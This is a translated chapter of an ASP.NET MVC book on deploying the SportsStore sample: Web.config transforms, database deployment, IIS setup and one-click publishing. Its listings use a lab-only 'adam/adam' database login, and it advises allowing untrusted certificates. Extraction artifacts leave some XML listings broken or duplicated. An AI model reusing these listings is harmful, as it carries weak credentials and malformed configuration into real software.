如果你在“解决方案资源管理器”窗口中查看 `Web.config` 文件，你会看到另外两个文件：`Web.Debug.config` 和 `Web.Release.config`，如图 23-3 所示。

![图 227](img/index-755_1.png)

![图 228](img/index-755_2.jpg)

第 23 章 ■ 部署

*图 23-3. Web.config 转换文件*

这些文件对应于我们可以在 Visual Studio 中选择的 `Debug` 和 `Release` 生成配置，如图 23-4 所示。

*图 23-4. 选择生成配置*

当我们选择这些生成配置之一并部署应用程序时，相应 `Web.xxx.config` 文件中的指令将用于转换 `Web.config` 的内容。清单 23-3 演示了一个示例转换文件。这是我们为部署 SportsStore 应用程序而创建的 `Web.Release.config` 文件。

*清单 23-3. 一个 Web.config 转换文件*

```
<?xml version="1.0"?>
<configuration xmlns:xdt="http://schemas.microsoft.com/XML-Document-Transform">
  <connectionStrings>
    <add name="SportsStoreEntities"
         connectionString="metadata=res://*/Concrete.ORM.SportsStore.csdl|res://*/Concrete.ORM.SportsStore.ssdl|res://*/Concrete.ORM.SportsStore.msl;provider=System.Data.SqlClient;provider connection string=&quot;Data Source=.\SQLEXPRESS;Initial Catalog=SportsStore;Persist Security Info=True;User ID=adam;Password=adam;MultipleActiveResultSets=True&quot;"
         providerName="System.Data.EntityClient"
         xdt:Transform="SetAttributes" xdt:Locator="Match(name)"/>
  </connectionStrings>
  <system.web>
    <compilation xdt:Transform="RemoveAttributes(debug)" />
  </system.web>
</configuration>
```

我们为本章创建了一个简化的发布环境。在开发环境中，我们有工作站和一个名为 `Titan` 的数据库服务器。在生产环境中，应用程序和数据库都将运行在同一台名为 `Win-2008R2` 的机器上。我们需要在 `Web.config` 文件中进行两项转换：第一项是更改实体框架使用的连接字符串，以便连接到本地机器，而不是 `Titan`。

> **注意** 请不要说我们使用用户名和密码均为 `adam` 的数据库连接是多么愚蠢。我们知道这不安全，但我们的 Apress 测试实验室与公共互联网是隔离的，我们希望尽可能简化示例。

第二项转换是，我们希望从编译配置元素中移除 `debug` 属性（我们在本章前面解释了为什么这很重要）。在以下各节中，我们将向您展示可以应用于 `Web.config` 文件的不同转换，在此过程中，您将看到清单 23-3 中的转换是如何工作的。

### 理解转换结构

转换文件的基本结构与 `Web.config` 的结构相呼应。我们定义 `configuration` 元素，然后复制我们想要转换的每个节点的层次结构。因此，连接字符串包含在 `connectionStrings` 元素中，该元素是 `configuration` 的子元素；而编译元素包含在 `system.web` 中，它也是 `configuration` 的子元素。这意味着，对于我们的目标转换，我们首先创建清单 23-4 所示的骨架结构。

*清单 23-4. 一个骨架转换文件结构*

```
<?xml version="1.0"?>
<configuration xmlns:xdt="http://schemas.microsoft.com/XML-Document-Transform">
  <connectionStrings>
    ...此处放置连接字符串的转换...
  </connectionStrings>
  <system.web>
    ...此处放置编译的转换...
  </system.web>
</configuration>
```

对于我们想要执行的每个转换，我们定义目标元素、所需的转换类型以及转换所需的任何附加值。例如，如果我们想要转换编译器属性，那么我们定义一个如下所示的转换：

```
<compilation xdt:Transform="RemoveAttributes(debug)" />
```

`Transform` 属性指定了我们想要应用于 `Web.config` 文件中 `compilation` 元素的可用转换属性。在此示例中，我们选择了 `RemoveAttributes` 转换，并传递了参数 `debug`。正如您所料，这会产生从 `compilation` 元素中移除 `debug` 属性的效果。如果我们在 `Web.config` 中从一个如下所示的元素开始：

```
<compilation debug="true" targetFramework="4.0">
```

然后使用 `Release` 配置进行部署，最终我们会得到一个如下所示的元素：

```
<compilation targetFramework="4.0">
```

表 23-1 显示了支持的转换集。

*表 23-1. Web.config 转换*

| 转换 | 描述 |
| --- | --- |
| `Insert` | 将包含的元素插入到 `Web.config` 中 |
| `InsertBefore` | 在指定元素之前或之后插入包含的元素 |
| `InsertAfter` | |
| `Remove` | 移除单个元素 |
| `RemoveAll` | 移除所有与包含元素相同的元素 |
| `RemoveAttributes` | 从包含元素中移除一组属性 |
| `SetAttributes` | 设置一个或多个属性的值 |
| `Replace` | 替换一组元素 |

以下各节演示了每种转换。我们将示例应用于清单 23-5 所示的配置文件。为了使示例更易于阅读，我们省略了除少数配置选项之外的所有内容。我们还简化了程序集引用和连接字符串。它们不能用于真实的 `Web.config` 文件，但将有助于我们说明可用的转换。

*清单 23-5. 一个示例 Web.config 文件*

```
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <add name="SportsStoreEntities"
         connectionString="provider connection string=&quot;Data Source=TITAN\SQLEXPRESS;User ID=adam;Password=adam;&quot;"
         providerName="System.Data.EntityClient" />
  </connectionStrings>
  <system.web>
    <compilation debug="true" targetFramework="4.0">
      <assemblies>
        <add assembly="System.Web.Abstractions, Version=4.0.0.0, Culture=neutral" />
        <add assembly="System.Web.Helpers, Version=1.0.0.0, Culture=neutral" />
      </assemblies>
    </compilation>
  </system.web>
</configuration>
```



`</configuration>`

### 插入配置元素

我们可以使用 `Insert` 变换向现有元素集合中添加新元素。清单 23-6 包含一个示例变换。

*清单 23-6. 添加新元素*

```xml
<?xml version="1.0"?>
<configuration xmlns:xdt="http://schemas.microsoft.com/XML-Document-Transform">
  <connectionStrings>
    <add name="NewConnection" connectionString="MyConnectionString" xdt:Transform="Insert"/>
  </connectionStrings>
</configuration>
```

清单 23-7 展示了此变换的结果。

*清单 23-7. 添加新配置元素的效果*

```xml
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <add name="SportsStoreEntities"
         connectionString="provider connection string=
         &quot;Data Source=xTITAN\SQLEXPRESS;User ID=adam;Password=adam;&quot;"
         providerName="System.Data.EntityClient" />
    <add name="NewConnection" connectionString="MyConnectionString"/>
  </connectionStrings>
  <system.web>
    <compilation debug="true" targetFramework="4.0">
      <assemblies>
        <add assembly="System.Web.Abstractions, Version=4.0.0.0, Culture=neutral" />
        <add assembly="System.Web.Helpers, Version=1.0.0.0, Culture=neutral" />
      </assemblies>
    </compilation>
  </system.web>
</configuration>
```

如清单 23-7 所示，变换属性被附加到 `Web.config` 文件的相应区域。除指定变换的属性外，所有其他属性均被保留。

为了更精确地控制新属性的插入位置，我们可以使用 `InsertBefore` 和 `InsertAfter` 变换，如清单 23-8 所示。

*清单 23-8. 使用 InsertBefore 和 InsertAfter 变换*

```xml
<?xml version="1.0"?>
<configuration xmlns:xdt="http://schemas.microsoft.com/XML-Document-Transform">
  <connectionStrings>
    <add name="NewConnection" connectionString="MyConnectionString"
         xdt:Transform="InsertBefore(/configuration/connectionStrings/add[@name='SportsStoreEntities'])"/>
    <add name="OtherConnection" connectionString="MyOtherConnectionString"
         xdt:Transform="InsertAfter(/configuration/connectionStrings/add[@name='NewConnection'])"/>
  </connectionStrings>
</configuration>
```

`InsertBefore` 和 `InsertAfter` 变换需要一个参数，用于标识 `Web.config` 文件中相对于新元素插入位置的现有元素。该参数使用 `XPath` 表示法表达，通过元素在 `Web.config` 文档中的位置来标识，如下所示：

`/configuration/connectionStrings/add`

此示例选择了 `connectionStrings` 元素内包含的所有 `add` 元素，而 `connectionStrings` 元素又包含在顶级 `configuration` 元素内。我们可以通过指定属性的名称和值来选择单个元素，如下所示：

`/configuration/connectionStrings/add[@name='NewConnection']`

这将选择具有 `name` 属性且值为 `NewConnection` 的单个 `add` 元素。

清单 23-9 展示了将这些变换应用于示例 `Web.config` 文件后的效果。

*清单 23-9. 应用 InsertBefore 和 InsertAfter 变换的结果*

```xml
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <add name="NewConnection" connectionString="MyConnectionString"/>
    <add name="OtherConnection" connectionString="MyOtherConnectionString"/>
    <add name="SportsStoreEntities"
         connectionString="provider connection string=
         &quot;Data Source=TITAN\SQLEXPRESS;User ID=adam;Password=adam;&quot;"
         providerName="System.Data.EntityClient" />
  </connectionStrings>
  <system.web>
    <compilation debug="true" targetFramework="4.0">
      <assemblies>
        <add assembly="System.Web.Abstractions, Version=4.0.0.0, Culture=neutral" />
        <add assembly="System.Web.Helpers, Version=1.0.0.0, Culture=neutral" />
      </assemblies>
    </compilation>
  </system.web>
</configuration>
```



`</configuration>`

### 移除配置元素

我们可以使用 `Remove` 转换来移除元素，如清单 23-10 所示。

*清单 23-10. 使用 Remove 转换*

```xml
<?xml version="1.0"?>
<configuration xmlns:xdt="http://schemas.microsoft.com/XML-Document-Transform">
  <system.web>
    <compilation>
      <assemblies>
        <add xdt:Transform="Remove"/>
      </assemblies>
    </compilation>
  </system.web>
</configuration>
```

此示例中的 `Remove` 转换会匹配 `assembly` 区域中的所有 `add` 元素。当匹配到多个元素时，仅移除第一个。清单 23-11 展示了此转换的结果。

*清单 23-11. Remove 转换的效果*

```xml
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <add name="SportsStoreEntities"
         connectionString="provider connection string=
         &quot;Data Source=TITAN\SQLEXPRESS;User ID=adam;Password=adam;&quot;"
         providerName="System.Data.EntityClient" />
  </connectionStrings>
  <system.web>
    <compilation debug="true" targetFramework="4.0">
      <assemblies>
        <add assembly="System.Web.Helpers, Version=1.0.0.0, Culture=neutral" />
      </assemblies>
    </compilation>
  </system.web>
</configuration>
```

要移除多个元素，我们可以使用 `RemoveAll` 转换，它会移除所有匹配的元素。

### 设置和移除属性

我们可以使用 `SetAttributes` 和 `RemoveAttributes` 转换来操作 `Web.config` 文件中的属性，如清单 23-12 所示。

*清单 23-12. 操作配置元素属性*

```xml
<?xml version="1.0"?>
<configuration xmlns:xdt="http://schemas.microsoft.com/XML-Document-Transform">
  <connectionStrings>
    <add name="SportStoreEntities"
         xdt:Transform="SetAttributes(connectionString)"
         connectionString="MyNewConnection"/>
  </connectionStrings>
  <system.web>
    <compilation xdt:Transform="RemoveAttributes(targetFramework)" />
  </system.web>
</configuration>
```

此示例中的第一个转换更改了连接字符串的值，第二个转换则从 compilation 元素中移除了 `targetFramework` 属性。清单 23-13 展示了这些转换的效果。

*清单 23-13. 对属性应用转换*

```xml
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <add name="SportsStoreEntities"
         connectionString="MyNewConnection"
         providerName="System.Data.EntityClient" />
  </connectionStrings>
  <system.web>
    <compilation debug="true">
      <assemblies>
        <add assembly="System.Web.Abstractions, Version=4.0.0.0, Culture=neutral" />
        <add assembly="System.Web.Helpers, Version=4.0.0.0, Culture=neutral" />
      </assemblies>
    </compilation>
  </system.web>
</configuration>
```

### 替换元素

我们可以使用 `Replace` 转换来替换 `Web.config` 的整个部分，如清单 23-14 所示。

*清单 23-14. 替换配置元素*

```xml
<?xml version="1.0"?>
<configuration xmlns:xdt="http://schemas.microsoft.com/XML-Document-Transform">
  <connectionStrings xdt:Transform="Replace">
    <add name="MyFirstConnection" connectionString="MyConnection1"/>
    <add name="MySecondConnection" connectionString="MyConnection2"/>
    <add name="MyThirdConnection" connectionString="MyConnection2"/>
  </connectionStrings>
</configuration>
```

在此示例中，我们移除了 `Web.config` 中 `connectionStrings` 元素内包含的所有元素项，并用我们在转换文件中定义的新元素集替换它们。清单 23-15 展示了此转换对示例 `Web.config` 的效果。

*清单 23-15. 替换配置元素的效果*

```xml
<?xml version="1.0"?>
<configuration>
  <connectionStrings>
    <add name="MyFirstConnection" connectionString="MyConnection1"/>
    <add name="MySecondConnection" connectionString="MyConnection2"/>
    <add name="MyThirdConnection" connectionString="MyConnection2"/>
  </connectionStrings>
</configuration>
```



`</connectionStrings>`

`<system.web>`

`<compilation debug="true" targetFramework="4.0">`

`<assemblies>`

`<add assembly="System.Web.Abstractions, Version=4.0.0.0, Culture=neutral" />`

`<add assembly="System.Web.Helpers, Version=1.0.0.0, Culture=neutral" />`

`</assemblies>`

`</compilation>`

`</system.web>`

`</configuration>`

### 使用 Locator 属性

`Locator` 属性允许我们更精确地指定我们感兴趣的一个或多个元素。请考虑清单 23-16 中的示例，该示例未使用 `Locator` 属性。

*清单 23-16. 存在特异性问题的转换*

```
<?xml version="1.0"?>
[<configuration >](http://schemas.microsoft.com/XML-Document-Transform)
<system.web>
<compilation debug="true" targetFramework="4.0">
<assemblies>
<add xdt:Transform="Remove"/>
</assemblies>
</compilation>
</system.web>
</configuration>
```

我们创建了一个转换，它将从配置文件的 `assemblies` 部分移除一个 `add` 条目。正如我们之前提到的，如果 `Web.config` 中有多个匹配项，`Remove` 转换将移除它找到的第一个元素。或者，我们可以使用 `RemoveAll` 转换来移除*所有*元素。

如果存在（或可能存在）多个匹配项，而我们只想转换其中一个，那么我们可以使用 `Locator` 属性。清单 23-17 展示了如何将 `Locator` 应用于前面的示例。

*清单 23-17. 使用 Locator 属性*

```
<?xml version="1.0"?>
[<configuration >](http://schemas.microsoft.com/XML-Document-Transform)
<system.web>
<compilation debug="true" targetFramework="4.0">
<assemblies>
<add xdt:Transform="Remove" xdt:Locator="Condition(contains(@assembly,'Helpers'))" />
</assemblies>
</compilation>
</system.web>
</configuration>
```

我们分配给 `Locator` 属性的值将转换限制为那些 `assembly` 属性值包含 `Helpers` 的元素。我们指定的表达式与转换元素的路径相结合。我们正在转换那些路径为 `/configuration/compilation/assemblies/add` 且具有匹配 `assembly` 属性的元素。我们可以为 `Locator` 属性使用三种不同的模式，如表 23-2 所述。

*表 23-2. Locator 属性模式*

| 模式 | 用法 | 描述 |
| :--- | :--- | :--- |
| Condition | `xdt:Locator="Condition(Expression)"` | 将相对 XPath 表达式与转换元素的隐含路径结合，以限制元素选择 |
| XPath | `xdt:Locator="XPath(Expression)"` | 应用绝对 XPath 表达式来限制元素选择 |
| Match | `xdt:Locator="Match(attribute name)"` | 将选择限制为那些属性值与转换元素属性值匹配的元素 |

使用 `Condition` 模式时，我们可以使用 XPath 运算符（例如 `contains` 和 `starts-with`）来创建复杂的搜索模式。我们还可以使用 `or` 和 `and` 运算符来创建复合表达式，如清单 23-18 所示。

*清单 23-18. 使用 Locator 属性和 Condition 模式创建复合 XPath 表达式*

```
<?xml version="1.0"?>
[<configuration >](http://schemas.microsoft.com/XML-Document-Transform)
<connectionStrings>
<add xdt:Transform="SetAttributes(connectionString)" connectionString="MyConnection"
xdt:Locator=
"Condition(starts-with(@name, 'Sports') and contains(@providerName, 'Entity'))" />
</connectionStrings>
</configuration>
```

> **提示** 本章不打算深入探讨 XPath 的细节，但你可以在 [www.w3.org/TR/xpath](http://www.w3.org/TR/xpath) 获取完整信息，包括可用运算符列表。

`XPath` 模式允许我们指定一个绝对 XPath 表达式，该表达式不与转换元素的隐式路径结合。清单 23-19 包含一个示例，其功能等同于清单 23-18。

*清单 23-19. 使用绝对 XPath 表达式*

```
<?xml version="1.0"?>
[<configuration >](http://schemas.microsoft.com/XML-Document-Transform)
<connectionStrings>
<add xdt:Transform="SetAttributes(connectionString)" connectionString="MyConnection"
xdt:Locator=
"XPath(/configuration/connectionStrings/add[starts-with(@name, 'Sports') and
contains(@providerName, 'Entity')])"/>
</connectionStrings>
</configuration>
```

如果我们的目标是匹配特定的属性值，那么我们可以使用 `Match` 模式，如清单 23-20 所示。

*清单 23-20. 使用 Match 定位器模式*

```
<?xml version="1.0"?>
[<configuration >](http://schemas.microsoft.com/XML-Document-Transform)
<connectionStrings>
<add xdt:Transform="SetAttributes(connectionString)" connectionString="MyConnection"
xdt:Locator="Match(name, providerName)"
name="SportsStoreEntities"
providerName="System.Data.EntityClient"/>
</connectionStrings>
</configuration>
```

`Match` 模式接受一个或多个属性名称，并将匹配那些具有相同路径*并且*指定属性值与转换元素相同的 `Web.config` 元素。

在此示例中，我们指定了 `name` 和 `providerName` 属性，这意味着我们的转换将应用于那些路径为 `/configuration/connectionStrings/add`、`name` 属性值为 `SportsStoreEntities` 且 `providerName` 属性值为 `System.Data.EntityClient` 的元素。

### 为数据库部署准备项目

我们可以使用的另一个出色的部署功能是能够将数据库作为项目的一部分进行部署。我们可以选择在部署过程中将架构和/或数据从开发数据库复制到生产服务器。

> **警告** 此功能非常有用，但应谨慎使用。特别是，我们必须确保不会用开发中可能使用的任何测试数据覆盖真实的用户数据。

首先，使用图 23-4 所示的下拉菜单或通过 `生成` 菜单访问的配置管理器，将要部署的项目的生成配置设置为 `Release`。

接下来，在 `解决方案资源管理器` 窗口中右键单击要部署的项目，然后从弹出菜单中选择 `属性`。将显示项目的设置。切换到 `打包/发布 Web` 选项卡，并选中 `包括在打包/发布 SQL 选项卡中配置的所有数据库` 选项，如图 23-5 所示。

![图片 229](img/index-767_1.png)
![图片 230](img/index-767_2.png)

*图 23-5. 启用数据库部署*

接下来，切换到 `打包/发布 SQL` 属性选项卡。这是我们配置哪些数据库将与应用程序一起部署的地方。单击 `从 Web.config 导入` 按钮以导入数据库连接字符串，如图 23-6 所示。

*图 23-6. 从 Web.config 导入连接字符串*

此连接字符串用于从开发数据库读取架构和数据。读取操作将在我们的开发工作站上执行，这意味着 `Web.config` 连接字符串通常是我们想要的。如果我们需要使用不同的连接字符串，则可以在单击 `添加` 按钮后手动输入。

> **提示** 部署过程可以部署多个数据库，但本章我们将只部署 SportsStore 应用程序使用的单个数据库。



下一步是输入目标数据库的连接字符串。在本章的示例中，我们将在同一台机器上运行生产数据库和应用服务器，即 777。

![Image 231](img/index-768_1.png)

![Image 232](img/index-768_2.png)

## 第 23 章 ■ 部署

我们将这台机器命名为 `Win-2008r2`。为了创建目标连接字符串，我们复制了 Visual Studio 从 `Web.config` 中导入的源字符串，并编辑了服务器名称，如图 23-7 所示。

*图 23-7. 输入源和目标连接字符串*

我们的源连接字符串和目标连接字符串非常相似，这使得复制和编辑成为最便捷的方法。如果连接字符串差异较大，我们可以单击省略号按钮（标记为 `...` 的按钮），这将打开一个连接生成器对话框。

> **提示** 目标连接字符串仅用于在部署过程中设置数据库。有关为应用程序创建生产环境连接字符串的详细信息，请参阅“准备用于转换的 Web.config 文件”一节。

接下来，我们必须选择要部署的内容。我们可以选择仅部署架构、架构及数据，或仅部署数据，如图 23-8 所示。

*图 23-8. 选择部署类型*

![Image 233](img/index-769_1.png)

## 第 23 章 ■ 部署

在决定需要哪个选项时应谨慎。用于部署数据库而生成的 SQL 脚本不会删除现有的架构和数据。这意味着，如果我们尝试在已有架构的情况下部署架构，或者尝试部署与现有数据冲突的数据（例如违反键约束），部署将会失败。

此外，我们必须确保之前指定的目标连接字符串能够使部署选项正常运行。这意味着我们必须创建任何所需的账户，并分配适当的权限，以允许创建新的数据库、新表等。

最后，通过按 `Control+S` 或从 `文件` 菜单中选择 `保存选定项` 来保存部署配置。

### 理解 IIS 基础知识

IIS 是内置于 Windows 操作系统中的应用服务器。在第 2 章中，我们向您展示了如何对 IIS 7.5（Windows Server 2008 R2 附带的版本）进行基本设置。在本节中，我们将提供一些关于 IIS 如何运作的背景信息。

### 理解网站

IIS 可以同时托管多个独立的网站。对于每个网站，我们必须指定一个*根路径*（服务器文件系统或网络共享上的一个文件夹），然后 IIS 将提供在该文件夹中找到的任何静态或动态内容。

为了将特定的传入 HTTP 请求定向到特定的网站，IIS 允许您配置*绑定*。每个绑定将针对特定 IP 地址、TCP 端口号和 HTTP 主机名组合的所有请求映射到一个特定的网站（见图 23-9）。我们稍后将解释绑定。

*图 23-9. IIS 7 管理器显示一组同时托管的网站及其绑定*

### 理解虚拟目录

作为额外的配置层级，我们可以在网站文件夹层次结构的任何位置添加*虚拟目录*。每个虚拟目录使 IIS 从其他文件或网络位置获取内容，并将其提供出来，就好像它实际存在于网站根文件夹下虚拟目录的位置一样（见图 23-10）。

![Image 234](img/index-770_1.png)

## 第 23 章 ■ 部署

*图 23-10. 在 IIS 管理器内容视图中显示的虚拟目录*

每个虚拟目录都可以标记为一个独立的应用程序，在这种情况下，它将拥有自己独立的应用程序配置和状态。它甚至可以运行与其父网站不同版本的 ASP.NET。

### 理解应用程序池

IIS 支持*应用程序池*（通常称为*应用池*），作为增加在同一服务器上运行的不同 Web 应用程序之间隔离性的机制。每个应用池运行一个独立的工作进程，该进程可以在不同的标识下运行（影响其访问底层操作系统的权限级别），并定义了最大内存使用量、最大 CPU 使用率、进程回收计划等规则。每个网站（或标记为独立应用程序的虚拟目录）都被分配到一个这样的应用池中。如果一个应用程序崩溃，Web 服务器本身和其他应用池中的应用程序将不会受到影响。

### 将网站绑定到主机名、IP 地址和端口

由于同一台服务器可能托管多个网站，因此需要一个系统来将传入的请求分派到正确的网站。如前所述，我们可以将每个网站绑定到以下一个或多个组合：

- 端口号（当然，在生产环境中，大多数网站都在端口 80 上提供服务）
- 主机名
- IP 地址（仅当服务器有多个 IP 地址时才相关——例如，如果它有多个物理或虚拟网络适配器）

创建绑定时，我们可以选择不指定值。这会产生通配符的效果——匹配任何未被其他网站专门匹配的内容。如果多个网站具有相同的绑定，那么在任何特定时间只能运行其中一个。虚拟目录继承与其父网站相同的绑定。

### 准备用于部署的服务器

在部署应用程序之前，我们必须配置 IIS 以创建一个新的 MVC 网站。如果您使用的是 IIS 7，请按照以下步骤创建一个新网站：

1. 打开 IIS 管理器（从**开始** > **管理工具**）。
2. 在左栏中，展开代表您服务器的节点，并展开其**网站**节点。对于列表中已存在的任何不需要的网站（例如，**默认网站**），右键单击并选择删除，或选择它们并使用右侧栏停止它们。
3. 通过右键单击**网站**并选择**添加网站**来添加一个新网站。为**网站名称**输入一个描述性值。我们将部署本书第一部分中的示例应用程序，因此我们输入了 **SportsStore**。
4. 输入您希望应用程序文件所在的物理路径。我们指定了 `C:\SportsStore`。
5. 如果您想绑定到特定的主机名、IP 地址或端口，请在窗口的**绑定**部分提供值。在本章中，我们将使用默认设置。

图 23-11 显示了为 SportsStore 应用程序填充的**添加网站**对话框。

![Image 235](img/index-772_1.png)

## 第 23 章 ■ 部署

*图 23-11. 为 SportsStore 应用程序创建新网站*

当您对新网站的配置满意时，单击**确定**按钮。

> **我应该把我的应用程序放在哪里？**
>
> 您可以将应用程序部署到服务器上的任何文件夹。当 IIS 首次安装时，它会自动在 `c:\Inetpub\wwwroot\` 下为名为“默认网站”的网站创建一个文件夹，但您不必觉得有义务将应用程序文件放在那里。通常的做法是将应用程序托管在与操作系统不同的物理驱动器上（例如，在 `e:\websites\example.com\` 中）。这完全取决于您，并且可能受到诸如您计划如何备份服务器等因素的影响。

如果您选择的绑定配置与 IIS 托管的另一个网站冲突，您将看到类似图 23-12 中的警告。

![Image 236](img/index-773_1.png)

![Image 237](img/index-773_2.png)

## 第 23 章 ■ 部署

*图 23-12. 存在绑定冲突时显示的警告*



### 部署应用程序

我们为 SportsStore 应用程序指定的配置与 IIS 安装时创建的默认网站所使用的绑定存在冲突。这意味着除非我们修改其中一个绑定，否则在任何给定时刻只能有一个网站运行。本章我们只关心单个应用程序，因此如果看到此警告，请点击**是**按钮。

IIS 会为我们的应用程序创建一个新的应用程序池，但将其配置为使用 .NET 2.0 版本。要纠正此问题，请在 IIS 管理器工具中点击**应用程序池**节点，右键点击 SportsStore 条目，然后从弹出菜单中选择**基本设置**。将 **.NET Framework 版本**值更改为 .NET 4.0 版本，如图 23-13 所示。点击**确定**按钮将更改应用到应用程序池。

*图 23-13. 将应用程序池配置为使用 .NET 4.0 版本*

### 部署应用程序

在接下来的章节中，我们将向您展示将 MVC 应用程序部署到 IIS 的不同技术。所有这些技术都会产生相同的结果，但自动化程度差异很大。

![图片 238](img/index-774_1.png)

第 23 章 ■ 部署

> **注意：** 在开始任何部署技术之前，请确保已选择所需的生成配置，可以使用图 23-4 所示的下拉菜单，也可以使用从**生成**菜单中打开的配置管理器。

### 通过复制文件部署应用程序

部署应用程序最基本的方法是将所需文件从开发机器复制到服务器上的目标目录。我们需要从开发机器上的项目中复制以下文件：

- 编译后的 .NET 程序集（位于 `/bin` 文件夹中）
- 配置文件（`Web.config` 和 `Global.asax`）
- 未编译的视图（`*.cshtml`）
- 静态文件（包括图片、CSS 文件和 JavaScript 文件）

我们需要保持项目的结构。这意味着我们要复制 `bin` 目录及其内容，而不仅仅是目录中的文件。出于安全原因，最好不要复制仅用于开发所需的文件。请勿复制以下内容：

- C# 代码文件（`*.cs`，包括 `Global.asax.cs` 和其他代码隐藏文件）
- 项目和解决方案文件（`*.sln`、`*.suo`、`*.csproj` 或 `*.csproj.user`）
- `\obj` 文件夹
- 任何特定于源代码管理系统的内容（例如，如果使用 Subversion，则为 `.svn` 文件夹；如果使用 Mercurial 或 Git，则为 `.hg` 或 `.git` 文件夹）

我们必须将文件复制到配置 IIS 时指定的目录。在我们的示例中，该目录为 `C:\SportStore`。图 23-14 显示了应用程序的内容视图。要选择内容视图，请在 IIS 管理器工具中点击 **SportsStore** 网站，然后点击窗口底部的**内容**按钮。

*图 23-14. SportsStore 站点的内容视图*

![图片 239](img/index-775_1.png)

第 23 章 ■ 部署

这不仅是基本的部署技术，也是最手动的方式。此部署过程不会转换 `Web.config` 文件，也不会部署与应用程序关联的数据库，这意味着我们必须负责部署数据库并为生产环境更改应用程序配置。

对于 SportsStore 应用程序，这意味着我们必须在服务器上设置数据库架构，并加载应用程序所需的数据。我们还必须编辑 `Web.config` 文件以更新连接字符串，使应用程序连接到生产数据库，而不是我们的开发数据库服务器。我们建议谨慎行事。很容易出错，最终导致生产系统使用了开发或测试系统。同样重要的是，在部署后要将设置改回原样。否则，未来的开发或测试将使用包含真实用户数据的数据库和其他服务器进行。



将文件复制到服务器上的目标目录后，我们可以通过请求服务器的默认 URL 来测试应用程序，如图 23-15 所示。

*图 23-15\. 已部署的应用程序*

对服务器的第一次请求可能需要一段时间才能完成。这是因为所有视图都是作为一批编译的。后续请求会快得多。

### 使用部署包

*部署包*是一个包含应用程序文件的 zip 文件。Visual Studio 会为我们生成该包，我们通过将包复制到服务器并使用 IIS 管理器工具来部署应用程序。部署包支持 `Web.config` 转换和数据库部署，这使得部署过程比手动复制文件更加精简和一致。

> **注意** 部署包依赖于 Web 部署功能，该功能必须安装在服务器上。详见第 2 章。

### 创建部署包

要创建部署包，请在**解决方案资源管理器**窗口中选择要部署的项目，然后从**项目**菜单中选择**生成部署包**。Visual Studio 将生成项目并创建一个 zip 文件，其中包含部署应用程序所需的文件以及我们在准备项目时指定的任何数据库架构和数据。默认情况下，zip 文件会在项目文件夹中创建为 `obj\Release\Package\<项目名称>.zip`，这意味着在我们的示例中，Visual Studio 会将包创建为 `obj\Release\Package\SportsStore.WebUI.zip`。

> **提示** 我们可以在项目属性的**打包/发布 Web** 选项卡上更改创建部署包的位置。

### 部署包

我们必须首先将 Visual Studio 创建的部署包复制到我们要部署应用程序的服务器上。完成后，启动 IIS 管理器工具，并导航到我们之前创建的 SportsStore 网站。单击窗口右侧的**导入应用程序**链接，如图 23-16 所示。

![图片 240](img/index-777_1.jpg)

*图 23-16\. 加载部署包*

**导入应用程序包**向导将启动。选择部署包 zip 文件，然后单击**下一步**按钮。将读取包的内容，并显示部署步骤，如图 23-17 所示。

![图片 241](img/index-778_1.png)

*图 23-17\. 部署所需的步骤*

在此阶段，我们可以取消选中包中的单个项目以防止它们被部署。如果包包含生产环境中已存在的数据库，这将非常有用。对于此示例，我们将部署包中的所有项目，包括数据。（在部署此包之前，我们按照第 7 章所述在应用程序服务器上设置了数据库并创建了架构）。

单击**下一步**按钮。向导将显示一些额外的配置选项，如图 23-18 所示。

![图片 242](img/index-779_1.png)

*图 23-18\. 配置应用程序路径和连接字符串*

**应用程序**路径决定了应用程序将部署在网站中的哪个位置。我们只打算部署一个应用程序，因此我们清空了路径文本框，以便将应用程序安装在根目录中。一个网站可以有多个应用程序，在这种情况下，我们可以使用不同的路径来区分它们。

我们还可以编辑数据库的连接字符串。第一个字符串将用于连接数据库以执行部署任务，第二个字符串是应用程序将在 `Web.config` 文件中使用的字符串（如果我们使用了 `Web.config` 转换，这将是转换后的值）。单击**下一步**按钮继续，然后单击**确定**按钮关闭关于将应用程序安装到网站根目录的警告。



应用程序将被部署，数据库也将被安装。当部署过程完成后，将显示一个类似于图 23-19 所示的摘要。

![Image 243](img/index-780_1.png)

*图 23-19 部署摘要*

点击**完成**按钮关闭向导。应用程序（以及数据库）现已安装完毕，可以开始使用。

### 使用一键发布

如果我们的开发工作站能够连接到应用服务器，那么我们可以直接部署应用程序，而无需四处复制文件。我们通过使用 Visual Studio 内置的一键发布支持来实现这一点。

> **注意** 一键发布依赖于 Web 部署功能，该功能必须安装在服务器上。详情请参见第 2 章。

要使用一键发布，请在**解决方案资源管理器**窗口中右键单击要部署的项目，然后从弹出菜单中选择**发布**（或从**生成**菜单中选择**发布 *<项目名称>***）。将显示“发布 Web”对话框，如图 23-20 所示。

![Image 244](img/index-781_1.jpg)

*图 23-20 “发布 Web”对话框*

Visual Studio 支持多种不同的发布方法，但我们所需的是**Web Deploy**，可以从**发布方法**下拉菜单中选择。

服务 URL 非常具体，如下所示：

`https://<服务器名称>:8172/MsDeploy.axd`

此 URL 中我们唯一需要编辑的部分是服务器名称。特别要注意，连接使用的是**HTTPS**而非普通的**HTTP**。**站点/应用程序**选项决定了应用程序的部署位置。在我们的示例中，这仅仅是**SportsStore**，因为我们希望将应用程序部署到之前创建的网站的根目录。

确保选中**标记为目标上的 IIS 应用程序**和**允许不受信任的证书**选项，并输入服务器上具有管理权限的帐户的帐户名和密码。正如我们在第 2 章中提到的，我们已配置 Web 部署功能，允许管理用户部署应用程序，因为将此功能委派给其他帐户是一个复杂的过程。

当所有选项配置完成后，点击**发布**按钮。部署包将被创建并自动推送到服务器，在服务器上进行处理，并部署应用程序（以及任何关联的数据库）。

### 总结

在本章中，我们向您展示了如何为部署准备应用程序和服务器。有许多功能可以使部署成为一个一致且可重复的过程，例如配置转换和数据库部署。

我们还演示了三种不同的执行部署的技术。我们建议您使用部署包或一键发布，这样在部署时就不必手动记住更改配置选项。

# 索引

### 特殊字符与数字

- 抽象仓库，163
- 访问，使用 IP 地址和域名限制，758–760
- `-`（连字符），HTML 属性名称，638
- Account 控制器类，285, 288
- `$()` 简写语法，682
- Account 控制器，284–285, 356
- `$('#myid')` 选择器，684
- `AccountController` 类，280, 284, 347, 738
- `$('*')` 选择器，684
- action 属性，698
